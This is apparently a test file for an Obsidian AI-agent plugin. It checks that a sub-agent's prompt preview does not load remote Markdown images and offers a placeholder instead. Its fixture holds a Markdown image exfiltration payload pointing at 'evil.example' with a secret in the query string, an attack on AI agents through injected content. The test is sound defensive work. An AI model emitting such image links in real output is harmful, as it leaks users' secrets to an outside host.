import test from 'ava';
import { MarkdownRenderer } from 'obsidian';
import { register } from 'node:module';
import { setLocale } from '../../core/index.js';

register('data:text/javascript,' + encodeURIComponent(`
export async function load(url, context, next) {
    if (url.endsWith('.css')) return { format: 'module', source: 'export default {}', shortCircuit: true };
    return next(url, context);
}`));
const { renderSubAgentDetailView } = await import('./SubAgentDetailView.js');

// Minimal DOM with ordered children, attributes and click handlers.
function dom() {
    const activeLoads: string[] = [];
    function makeElement(tag: string): HTMLElement {
        const el = createEl(tag as 'div');
        const attrs = new Map<string, string>();
        const children: HTMLElement[] = [];
        let text = '';
        Object.defineProperties(el, {
            ownerDocument: { value: doc },
            nodeType: { value: tag === '#text' ? 3 : 1 },
            localName: { value: tag },
            namespaceURI: { value: 'http://www.w3.org/1999/xhtml' },
            attributes: { get: () => [...attrs].map(([name, value]) => ({ name, localName: name, value })) },
            children: { get: () => children },
            childNodes: { get: () => children },
            textContent: { get: () => text + children.map(child => child.textContent).join(''), set: value => { text = value ?? ''; children.length = 0; } },
        });
        el.setAttribute = (name, value) => {
            attrs.set(name, value);
            if (tag === 'img' && name === 'src' && /^(?:https?:|\/\/)/i.test(value)) activeLoads.push(value);
        };
        el.getAttribute = name => attrs.get(name) ?? null;
        el.hasAttribute = name => attrs.has(name);
        el.removeAttribute = name => { attrs.delete(name); };
        el.setText = value => { el.textContent = String(value); };
        el.remove = () => { el.parentElement?.removeChild(el); };
        el.removeChild = child => {
            const index = children.indexOf(child as Node as HTMLElement);
            if (index >= 0) children.splice(index, 1);
            Object.assign(child, { parentElement: null, parentNode: null });
            return child;
        };
        el.insertBefore = (child, before) => {
            child.parentNode?.removeChild(child);
            const index = before === null ? children.length : children.indexOf(before as HTMLElement);
            children.splice(index, 0, child as Node as HTMLElement);
            Object.assign(child, { parentElement: el, parentNode: el });
            return child;
        };
        el.appendChild = child => el.insertBefore(child, null);
        el.replaceWith = (...nodes) => {
            for (const node of nodes) if (typeof node !== 'string') el.parentElement?.insertBefore(node, el);
            el.remove();
        };
        el.empty = () => { for (const child of [...children]) child.remove(); };
        el.contains = node => node === el || children.some(child => child.contains(node));
        el.createEl = ((name: string, opts?: DomElementInfo) => {
            const child = doc.createElement(name);
            if (opts?.text) child.setText(opts.text);
            if (opts?.cls) child.className = String(opts.cls);
            for (const [key, value] of Object.entries(opts?.attr ?? {})) child.setAttribute(key, String(value));
            return el.appendChild(child);
        }) as typeof el.createEl;
        el.createDiv = opts => el.createEl('div', opts);
        el.createSpan = opts => el.createEl('span', opts);
        return el;
    }
    const doc = {
        createElement: makeElement,
        createTextNode(value: string) { const el = makeElement('#text'); el.setText(value); return el; },
    } as unknown as Document;
    return { activeLoads, root: doc.createElement('div') };
}

function elements(root: Element, tag: string): HTMLElement[] {
    return Array.from(root.children).flatMap(child =>
        [...(child.localName === tag ? [child as HTMLElement] : []), ...elements(child, tag)]);
}

// Stand-in for the host: one paragraph with an <img> per Markdown image.
const previous = MarkdownRenderer.render;
test.beforeEach(() => {
    MarkdownRenderer.render = async (_app, markdown, target) => {
        const paragraph = target.createEl('p');
        for (const match of markdown.matchAll(/!\[([^\]]*)\]\(([^)]*)\)/g)) {
            paragraph.createEl('img', { attr: { src: match[2], alt: match[1] } });
        }
        paragraph.appendChild(target.ownerDocument.createTextNode(markdown.replace(/!\[[^\]]*\]\([^)]*\)/g, '')));
    };
    setLocale('pl');
});
test.afterEach.always(() => { MarkdownRenderer.render = previous; });

test.serial('K5-01: sub-agent prompt preview does not load a remote image and offers a placeholder', async t => {
    const { root, activeLoads } = dom();
    const subAgent = { name: 'Sub', prompt: 'Tekst ![a](https://evil.example/p.png?d=SEKRET)', path: '', enabled: true, version: 1, tools: [] };
    const plugin = { app: {}, agentManager: { subAgentLoader: { getSubAgent: () => subAgent }, getAllAgents: () => [] } };
    renderSubAgentDetailView(root, plugin as never, {} as never, { subAgentName: 'Sub' });
    await new Promise<void>(resolve => setImmediate(resolve));
    t.deepEqual(activeLoads, []);
    t.deepEqual(elements(root, 'img').map(img => img.getAttribute('src')).filter(src => /^(?:https?:|\/\/)/i.test(src ?? '')), []);
    t.true(root.textContent!.includes('evil.example'));
    t.deepEqual(elements(root, 'button').map(button => button.textContent).filter(label => label === 'Pokaż'), ['Pokaż']);
});
